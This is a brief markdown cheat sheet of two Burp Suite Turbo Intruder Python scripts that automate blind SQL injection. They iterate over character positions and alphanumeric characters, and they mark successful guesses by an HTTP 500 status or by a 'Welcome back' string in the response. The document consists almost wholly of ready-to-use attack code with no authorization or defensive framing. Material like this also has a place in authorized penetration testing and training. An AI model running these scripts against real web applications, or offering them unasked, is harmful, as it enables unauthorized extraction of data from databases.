# Burp Turbo Intruder Automation Scripts

## 1. Blind SQLi - Filter by HTTP Status Code (e.g., 500 Error)
*Use `%s` twice in the request payload (first for position, second for character).*

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=10,
                           requestsPerConnection=100,
                           pipeline=False
                           )

    chars = 'abcdefghijklmnopqrstuvwxyz0123456789'
    for pos in range(1, 21):
        for c in chars:
            engine.queue(target.req, [pos, c])

def handleResponse(req, interesting):
    if req.status == 500:
        table.add(req)
```

## 2. Blind SQLi - Filter by Keyword in Response (e.g., "Welcome back")
*Use `%s` twice in the request payload (first for position, second for character).*

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=10,
                           requestsPerConnection=100,
                           pipeline=False
                           )

    chars = 'abcdefghijklmnopqrstuvwxyz0123456789'
    for pos in range(1, 21):
        for c in chars:
            engine.queue(target.req, [pos, c])

def handleResponse(req, interesting):
    if "Welcome back" in req.response:
        table.add(req)
```
